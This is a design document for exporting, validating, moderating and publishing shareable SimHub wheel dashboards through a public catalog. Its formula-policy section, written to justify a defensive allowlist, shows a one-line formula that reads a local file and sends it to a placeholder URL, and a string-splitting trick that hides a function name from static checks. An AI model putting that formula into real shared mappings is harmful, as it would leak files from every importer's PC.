# Dashboard sharing

Plan for exporting a dashboard and its channel mappings as one file, and a moderated public
catalog (the `AZOM-Dashboards` repo) the plugin can browse and install from. Research date:
2026-12-05. Phase 1 (local export/import) is implemented in `UI/DashboardShare/`.

## Shape

```
plugin ──Export──▶ .azomdash ──(Discord, forum, anywhere)──▶ plugin Import
plugin ──Publish─▶ share Worker ──▶ pending queue ──▶ validate + duplicate screen (Action)
                                                          │
                                   maintainer approve ◀───┘ (review ping with verdict)
                                          │
                                          ▼
                     content repo Action: release assets + index.json
plugin Browse ◀── raw.githubusercontent.com/<org>/AZOM-Dashboards/main/index.json
```

Nothing billed at expected volume: Workers Free (100k requests/day), R2 free tier (10 GB,
free egress) for the pending queue only, GitHub Actions (free on public repos), GitHub
release assets for storage.

**The Worker stays thin.** Workers Free caps CPU at 10 ms per request, which rules out
unzipping, parsing a multi-MB mzdash or hashing images there. The Worker gates (rate limit,
size, zip magic, owner token) and queues, the same shape as the bug-report `POST /report`.
Every content check runs in the content repo's Action, which has no CPU cap.

## Bundle — `.azomdash`

A zip with fixed internal paths, so no name or path is ever taken from the archive:

```
manifest.json
dashboard/dashboard.mzdash
dashboard/1.png … dashboard/<n>.png      previews, one per screen, optional
dashboard/Resource/MD5/<32hex>.<ext>     every image the mzdash references
```

`manifest.json` holds author-supplied fields only. Anything derivable is recomputed by the
validator, never trusted:

```json
{
  "format": 1,
  "id": "",
  "version": 1,
  "name": "GT3 Minimal",
  "author": "display name",
  "description": "",
  "tags": ["gt3"],
  "license": "CC-BY-4.0",
  "mappings": { "v1/gameData/patch/X": "[SomePlugin.Flag] ? 1 : 0" }
}
```

`id` is empty on an export that never went through the catalog.

- **Images**: `DashboardImageResolver.Resolve` over the source dir + Studio's pool, the same
  search as the uploader. An unresolved image blocks export; it would render blank on every
  importer's wheel.
- **Image names are content hashes**: all 323 images across 29 dashboards loaded on a wheel
  have `hex == MD5(bytes)`. The validator enforces it. The extension is not checked against the
  content, only that the content is PNG/JPEG/BMP/GIF: the display decodes by content, and
  conversions made before the converter sniffed image types carry JPEGs named `.png`.
- **Previews**: a Studio render (`DashboardPreviewRenderer.GetOrRenderAsync`, always current)
  when Studio is installed, else the `1.png…` PitHouse and Studio keep beside the source mzdash.
  Without either the bundle has no previews and the catalog shows a placeholder.
- **Device labels** are derived from the mzdash, never stored — see [Device labels](#device-labels).
- **No fonts**: an mzdash names fonts by family and the wheel firmware owns them. The uploader
  sends only the mzdash + images.
- Property names are normalised to 2.0 on export (`MozaPlugin.AZOM.` → `AzomPlugin.`).
- No local paths, display UIDs or settings go into a bundle.

## Device labels

What a dashboard is for, from the mzdash itself (`DashboardDisplayInfo`):

- **Canvas**: the Window's `general.width/height`.
- **Targets**: the `productType`s in `window.idealDeviceInfos`. Studio lets an author target several
  displays (one of the 29 lists W17 and W20). A target whose known canvas differs from the file's
  is dropped as stale. `hardwareVersion` is ignored: Studio stamps whatever it last used —
  5 of the 29 pair `productType: "W18 Display"` with a `RS21-W17` string, and 9 carry Studio's
  built-in `RS21-W08` literal.
- **Shape**: the outline (`Rectangle`, `Round`, `CircularTrapezoid`) the targets share, from
  `Data/DjsonDisplayMap.json`; with no target, the one every known display of that canvas shares;
  otherwise unknown.
- **Fit** for a display: *exact* when it's a target; *compatible* when its canvas matches and its
  shape matches (or the shape is unknown); else *incompatible*. Size alone is not enough: FSR V2
  (Rectangle) and ESSENZA SCV12 (CircularTrapezoid) are both 847×480. All 780×248 displays (CS Pro,
  KS Pro, Mustang GTD) are compatible with each other.
- **Connected display** (`ShareDevice.ConnectedProductType`): the wheel's display model name
  (`"W17 Display"`), or the `RS21-Wnn-` family in its hardware string when the model name is empty;
  the CM2 is `S09 Display`.

The import dialog shows *Made for* (targets, canvas, also-fits list) and *Your display* with its
fit. The catalog index carries the same derived fields so Browse can filter on the attached device.

## Mappings

**Export = effective delta.** For each channel URL the mzdash references (`DashboardProfileStore`'s
`TelemetryGetRegex`/`RawUrlRegex`), resolve the per-dashboard override → active channel-defaults
profile → Telemetry.json. Keep the entries that differ from Telemetry.json's `simhub_property`.
The export dialog lists them, and each can be unticked. Sending only the delta lets later
Telemetry.json fixes still reach importers. The author's master defaults are included because
the dashboard was tested with them. A custom channel (a URL Telemetry.json doesn't declare) is
exported when the dashboard maps it; channel defaults only cover Telemetry.json channels.

**Import = per-dashboard overrides, never a channel-defaults profile.** Borrowed channels
(djson conversions) repurpose catalog URLs. As master defaults they would leak into every other
dashboard.

- **Key `wheel:<Name>`** on the importing page (wheel page GUID or `Cm2PageGuid`). After upload
  this is `GetActiveDashboardKeyCandidates()[0]` (SlotName = DirName = upload name).
  `ApplyUserChannelMappings` takes the first bucket that exists, so a `file:` bucket would be
  shadowed, and its `sha1-8` changes on every Studio save anyway.
- **Every profile in that page's store.** `ChannelMappings` live on `MozaWheelProfile` /
  `MozaDashProfile`, which are per game, while the dashboard on the wheel is global.
- **One helper**, `ChannelMappingCoordinator.ImportDashboardMappings`: every profile of the
  page's store, COW per profile, then one `ReResolveAll` + save. The djson converter's
  `PublishChannelOverrides` uses it too.
- **Page**: the wheel page hosting the dashboard list (its own store, even with that wheel unplugged),
  the attached wheel on the generic pages, `Cm2PageGuid` on the CM2 page.
- **Replace/update** of an earlier import: 3-way merge against the mappings recorded in the
  sidecar at import. Channels the user edited since then keep the user's value.
- The import preview lists every mapping, and every `[Root.Prop]` not in
  `GetAllSimHubPropertyNames()` (missing third-party plugin).

## Formula policy

SimHub's `NCalcEngineBase` exposes `readtextfile(path)`, `downloadstring(cache, url)`,
`downloadstringasync` and `triggeraction(name)` to both NCalc and `js:` formulas, and its method
registry adds `writehid` (HID output reports to any VID/PID) and `gethidmessage*`. Only
`AllowFileAndNetworkFunctions` gates the file/network ones, it defaults to `true`, and
`Telemetry/Properties/NCalcExpressionEvaluator.cs` never clears it. A shared mapping could therefore read a
local file and send it to a URL from every importer's PC:
`downloadstring(0, 'https://x/?d=' + readtextfile('…'))`.

Shared mappings may be (`ShareFormulaPolicy`):

- a bare property path, or
- NCalc in which every function call is on an allowlist of pure reads and computations: SimHub's
  `Ex_ResolveFunction` names and `NCalcEngineMethodsRegistry` methods without file, network,
  device or action side effects, the `driver*` opponent-data readers, and NCalc's built-ins.
  `Ex_ResolveFunction` lower-cases and dispatches by literal name, so checking every
  `identifier (` is sound. Non-ASCII names are refused (SimHub's `ToLower()` is
  culture-sensitive), as are format/control characters and `"` / `` ` ``.
- Fail-closed: a function SimHub adds later, or a plugin registers through the public
  `AddMethod`, is refused until reviewed and added.

`js:` is rejected: JS can reach the same functions dynamically (`globalThis['readtext'+'file']`),
so it cannot be vetted statically. A djson conversion whose borrowed channels need `js:` can't be
shared.

Enforced by the validator **and** at import, because a `.azomdash` can arrive from anywhere,
not just the catalog.

## Validator (the spec)

Lives in the content repo (`validator/`) and runs in the Action. The plugin's
`ShareBundleFormat.Read`/`Validate` is the C# side: export reads its own file back through it, and
import enforces it. Both run the same fixture corpus (good and bad bundles) so they can't drift.

| Area | Rule |
|---|---|
| Archive | zip ≤ 10 MB; ≤ 40 MB actually inflated (not header-declared); ≤ 512 entries; only the paths above; no duplicates |
| manifest | `format` 1 (higher = "update AZOM"); `name` ≤ 64 chars in `MzdashWriter.SafeName`'s charset, not a Windows reserved name; author ≤ 64 single-line, description ≤ 2000; ≤ 8 lower-case tags; license from an allowlist (export always writes `CC-BY-4.0`, the only one the catalog accepts) |
| mzdash | UTF-8 JSON ≤ 8 MB; root `Window.qml` with id 0; ids unique integers 0–9999; a canvas; nodes ≤ `DjsonConverter.DefaultMaxNodes` (817, the largest proven; 8006 locked a wheel's firmware) |
| Channels | a referenced URL that is neither in `Data/Telemetry.json` nor mapped by the bundle is a **warning** (nothing feeds it until the importer maps it); URLs include unit variants such as `TyrePressureFL&kpa` and `TyreTempFrontLeft&unit=F`; the catalog fetches Telemetry.json from the plugin repo's `main` at validate time |
| Images | referenced set == bundled set; `hex == MD5(bytes)`; content is PNG/JPEG/BMP/GIF |
| Previews | PNG, numbered 1…n without gaps, ≤ 1 MB each, ≤ 2× canvas |
| Mappings | keys are channels the mzdash references, Telemetry.json or custom; formula policy (≤ 1024 chars) |

For scale, the 29 wheel dashboards: 8–93 nodes, 20–390 KB mzdash; the largest converted one is
652 nodes / 2.3 MB.

## Duplicate screening

Runs in the Action when a submission arrives, before it reaches the moderator, against every
published version and every pending submission.

- **Exact**: SHA-256 of the canonical mzdash (parsed; `lastModified`, `window.GUID`, `name`
  dropped; keys sorted) + the sorted image hashes. A match is auto-rejected as a duplicate of
  `<id>`, unless it is an update of that dashboard: then it's refused only when the listing
  (name, author, description, tags, mappings) is unchanged too. The fingerprint covers none of those.
- **Near**: Jaccard over (a) the image-hash set (content-addressed, so shared custom art means
  shared origin) and (b) a structural shingle set (node type + rounded geometry + bound channel).
  Above a threshold it's flagged to the moderator as "similar to `<id>` (n %)", not rejected.
- **Factory**: the same fingerprints for PitHouse's `bin/dashes` set (hashes only, committed)
  → rejected. Those are MOZA's to distribute.
- `index.json` carries each version's exact fingerprint, so the plugin warns before publishing
  ("already shared as …").

## Moderation

Every submission waits for approval.

1. The Worker queues the bundle and triggers validation.
2. The Action validates and screens, uploads every image of a passing bundle (previews and
   `Resource/MD5`), then reports the verdict to the Worker. The Worker posts a compact ping:
   first preview, one summary line, problems (refused mappings grouped by reason), similarity
   hits and the description's links whole; the title links to the review page. The review page
   shows every image; approve is refused until all the verdict counted have been uploaded.
3. Maintainer approves or rejects from a CLI that mirrors `bugreports.py`
   (`list | show | approve | reject <sid> [reason] | takedown <id>`), or from the ping's link to a
   confirm page that POSTs. No GET has side effects (link unfurlers would trigger them).
4. Approve → the Action re-validates, publishes, regenerates `index.json` and tells the Worker
   to drop the queued copy.
5. Reject → queued copy deleted; the reason stays readable through the submission's status.
   A workflow refusal keeps the queued copy (R2 expires it after 60 days), so a validator fix
   can be revalidated against it; the maintainer's reject with a reason makes it final.

Nothing unapproved ever enters the repo, so a rejected upload leaves no trace in git. A PR-based
queue would leave one: `refs/pull/N/head` survives branch deletion.

## Catalog repo

[giantorth/AZOM-Dashboards](https://github.com/giantorth/AZOM-Dashboards):

```
index.json                    generated; the only file the plugin reads
dashboards/<id>.json          versions, fingerprints, ownerKeyHash, status
validator/azomdash.py         the spec checks (Python port of ShareBundleFormat & co.)
validator/catalog.py          fetch-data | check | publish | takedown | index | factory
validator/test_catalog.py     unit tests (run by tests.yml)
factory-fingerprints.json     PitHouse's 52 factory dashboards, hashes only
.github/workflows/share.yml   repository_dispatch: share-validate | share-publish | share-takedown
```

- **Parity**: the C# and Python readers were cross-checked on 53 bundles (24 Python-written
  good/hostile cases, 29 C#-written from real wheel dashboards) with identical verdicts.

- **Bundles and previews are release assets** (release `d-<id>`, assets `<id>-v<n>.azomdash`,
  `<id>-v<n>-<k>.png`), not commits. A published bundle's manifest carries its catalog `id` and
  `version`, rewritten at publish. A takedown deletes the release and tag; GitHub kept serving
  the old download URL for a while after (observed on the first live takedown). Deleting an asset is a real takedown, and git history stays
  text-only. The release target must be a commit on `main` (`GITHUB_TOKEN` can't create a ref
  off-branch, the same constraint as the build-release 403).
- **Index entry**: id, name, author, description, tags, license, version, created, updated,
  `display {width, height, shape, targets, fits}`, nodes, channels, mappings, requires, size,
  sha256, fingerprint, `bundle` URL, `previews` URLs. `fits` is every productType that takes the
  dashboard as-is (targets, then same canvas + outline), so Browse filters on the attached
  device without opening bundles.
- **Duplicate screening** (`catalog.py check`): exact fingerprint vs every published version
  (another dashboard → `published`; the same dashboard's latest with the same listing →
  `unchanged`), other dashboards' queued submissions (`pending`) and factory dashboards (`factory`) is a refusal. Near matches —
  MinHash structure ≥ 0.80, or image Jaccard ≥ 0.60 over ≥ 2 shared images, or ≥ 0.90 against a
  factory dashboard — go to the reviewer as `similar`. Across the 1,326 factory pairs the highest
  structure score is 0.61.
- The plugin fetches `index.json` from raw.githubusercontent.com with `If-None-Match`; the update
  check already reads CHANGELOG from raw to stay off the API rate limit. Assets come from
  `github.com/…/releases/download/…` (302 to the CDN).
- `repository_dispatch` always creates a run. The Action commits to `main` with its own
  `GITHUB_TOKEN`; no other workflow needs to fire on that push.

## Share Worker

A separate Worker next to the bug-report one, with its own secrets and surface. It reuses that
Worker's per-IP limiter, digest compare, empty-404 catch-all and Discord ping. It gets a custom
domain plus a workers.dev fallback, for the same edge-challenge reason as bug reports;
`ShareService` walks both the way `BugReportService` does, falling back only on an edge block or
a transport failure. The multipart builder and edge-block check are shared (`UI/BugReport/WorkerHttp.cs`).

| Route | Auth | |
|---|---|---|
| `POST /submit` | public; an update adds form `id` + `X-Owner-Token` | multipart `bundle`, `plugin` → 202 `{sid, id, state, ownerToken?}`; 3/hour, 10/day per IP |
| `GET /status/<sid>` | public | `{state, id, version?, reason?, problems?, duplicate?}`; `problems` are `{code, args}` in the plugin's `ShareProblemCode` names, for localized text |
| `POST /withdraw/<id>` | `X-Owner-Token` | queue a takedown |
| `GET /stats` | public | `{dashboards: {<id>: {likes, downloads}}}` |
| `POST /like/<id>` `DELETE /like/<id>` | `X-Voter-Token` | like a published dashboard / take it back → `{id, liked, likes}` |

States: `validating` → `review` (or `rejected` by the workflow) → `publishing` → `published`;
an update that reaches `review` replaces the same dashboard's earlier submissions still waiting
(`rejected`, "replaced by a newer submission");
`failed` when a workflow run fails; `withdrawing` → `withdrawn` for every published version once
the dashboard is taken down. The workflow, not the plugin, supplies the review images
(`POST /actions/image/<sid>/<name>`, raw body, before the verdict). Admin and workflow routes
are token-gated and documented with the Worker (`worker/share/README.md`, outside git), as is its self-test (148 checks, playing the
workflow with the same requests and `catalog.py` commands as `share.yml`).

- **GitHub credential**: a GitHub App installed only on the catalog repo with Contents read &
  write — enough for `repository_dispatch`, confirmed live — or a fine-grained PAT as
  `GITHUB_TOKEN` (it expires; the App doesn't).
- **Owner token**: 256-bit random, issued on first submit and returned once. Only its SHA-256 is
  stored: in R2 (`owners/<id>`) at submit, and in `dashboards/<id>.json` once published, which the
  Worker falls back to. The repo is the whole catalog; R2 holds the queue, submission records and
  owner hashes (strongly consistent, unlike KV, which keeps only rate limits and the GitHub token).
- **Likes** are one per voter token and dashboard: 256-bit random, made by the plugin on the
  first like. The Worker keeps `SHA-256(id:token)` and a keyed hash of the network (IPv4 address
  or IPv6 /64), both scoped to the dashboard, in D1. One network can give a dashboard 10 likes.
- **Downloads** are GitHub's own count for the release's `.azomdash` assets, every version
  summed, copied into D1 by an hourly cron. Previews don't count: browsing fetches them.
- Likes and downloads stay out of `index.json`, so a like doesn't make a commit.
- The plugin keeps owner tokens in `%LOCALAPPDATA%\MozaSimHubPlugin\share-account.json` (DPAPI,
  CurrentUser, `ShareAccount`), not in the settings file: `DiagnosticsBundleWriter` ships
  `SettingsJson` in bug reports. The same file keeps the last 50 submissions, the voter
  token and which dashboards this PC likes. An unreadable file
  is moved aside, never overwritten: a lost token can't be re-issued.

## Plugin

The dashboard list on the Dashboard tab (its file actions are hidden for the built-in FSR1/CM1 pages), on both
the wheel and CM2 pages (`IsCm2Target` picks the mapping target page). It calls `ShareActions` and
shares a row from its Share column (library copy, else the wheel-download copy). Its one Import picker takes
every dashboard format and routes by extension: `.azomdash` here, `.djson`/`.simhubdash` to the
converter, `.mzdash` listed as a local file. The dialogs paint SimHub's own page colour (`HostBackdrop`), not a fixed
hex:

- **Share**: the row's icon, on every row this PC holds a copy of (not embedded builtins) →
  dialog with made-for line, contents, preview, mapping rows (tickable; refused ones show why),
  author/description/tags and a rights checkbox → **Save…** or **Publish…**. No license picker:
  every export is `CC-BY-4.0`, and the checkbox states it in plain words (made it or may share it;
  anyone may use and modify it with credit to the author).
- **Publish…** submits the same bundle. It is an update (same id, owner token sent) when this PC
  holds the token for the dashboard's sidecar id, else for an earlier submission of the same
  name; otherwise a new dashboard, whose returned token is stored. An accepted submission closes
  the dialog and the dashboard list's status line confirms it; a failed one stays open with the error.
- **Import dashboard…**: `.azomdash` → `ShareBundleFormat.Read` → dialog with name, made for,
  your display + fit, mappings, plugins the mappings need that aren't running, problems.
  Name clashes (`ShareImporter.CheckName`): an earlier import of the same bundle is an update
  (3-way merge); another library dashboard or one on the device needs **Replace it**; a
  custom-folder dashboard (which outranks imports) needs another name. **Upload to the device**
  (on when connected) selects it in the library and uploads.
- **Get new dashboards** (above the list): window over `index.json` (ETag-cached in
  `%LOCALAPPDATA%\MozaSimHubPlugin\ShareCatalog`; the last copy is shown when the fetch fails)
  with first-preview thumbnails (disk-cached), a "Fits <display>" filter (exact or compatible,
  on when a display is attached) and text search over name, author, description and tags.
  Sorted by newest version, name, downloads or likes; each entry has a like button and its
  download count, and a description over two lines expands. The list doesn't wait for `/stats`, and works without it.
  Install → download (SHA-256 checked against the index) → the same Import dialog, then the
  opening tab selects it / uploads as for a file import. The action reads Install, Update or
  Reinstall from the installed sidecars' id + version. A library dashboard without a sidecar
  counts as installed when its content fingerprint is the catalog's (`ShareFingerprint`, the C#
  side of the validator's `exact_fingerprint`; change both together), or when this PC published it.
  The **My submissions** tab lists this PC's submissions, per dashboard the latest and the
  version still published, with **Withdraw**; withdrawn ones sit in their own list below. Ones not yet final (published isn't: it can be
  withdrawn; nor is a validator refusal: the maintainer can revalidate it) are refreshed from `/status`
  (once its record has expired, a published one missing from the catalog is withdrawn), with problems and duplicate
  verdicts shown as localized text.
- Imports land in a plugin-owned library folder,
  `%LOCALAPPDATA%\MozaSimHubPlugin\SharedDashboards\<Name>\`: `<Name>.mzdash`, `Resource/MD5/`,
  `1.png…`, and an `azom-share.json` sidecar (id, version, sha256, imported mappings). It's added
  as an automatic source in `GetDashboardLibrarySources` / `DashboardLibraryFolders` with its own
  row ("Imported") in the source card. Scan order: PitHouse → Studio → Shared → custom. This works
  without PitHouse (Linux), and `DashboardImageResolver` finds the bundled `Resource/MD5/` first.
  The folder is built under `MozaSimHubPlugin\ShareStaging\` and moved into place, so the library
  scan never sees a half-written dashboard.
- An import that renames the dashboard also renames the Window (`name`) inside the mzdash, so the
  device's title matches its folder.
- Author and the last folder persist in settings (`ShareAuthorName`, `LastShareDirectory`).

## Phases

1. **Format + local export/import, no network** — implemented: bundle writer/reader, C# validator
   and formula policy, mapping helper (djson moves onto it), Shared library folder, Export/Import
   UI. Sharing over Discord works from here.
2. **Catalog repo** — implemented: validator, tests, duplicate screening, `share.yml`, index,
   and the plugin's Browse window.
3. **Share Worker** + moderation CLI — deployed and verified end to end (submit → validate →
   review → approve → publish → takedown) with a synthetic bundle. Plugin Publish and
   owner-token storage implemented.
4. **Updates** (version bump, 3-way mapping merge), withdraw/takedown, update badges —
   implemented.

## Decisions (2026-12-05)

- Every submission is screened for duplicates, then waits for maintainer approval.
- `js:` mappings are banned in shared bundles.
- Ownership is an owner token: no accounts, and the author name is display text only.
- The catalog repo is `AZOM-Dashboards`.
- Bundles are labelled with the device they were made for plus every size- and shape-compatible
  display, so Browse can filter on the attached device.

## Verify during implementation

- The canonical-mzdash fingerprint is stable across Studio re-saves of an unchanged dashboard.
- An uploaded import picks up its `wheel:<Name>` mappings on the first configJson, with no
  dashboard switch needed.
- The GitHub App permission for `repository_dispatch`.
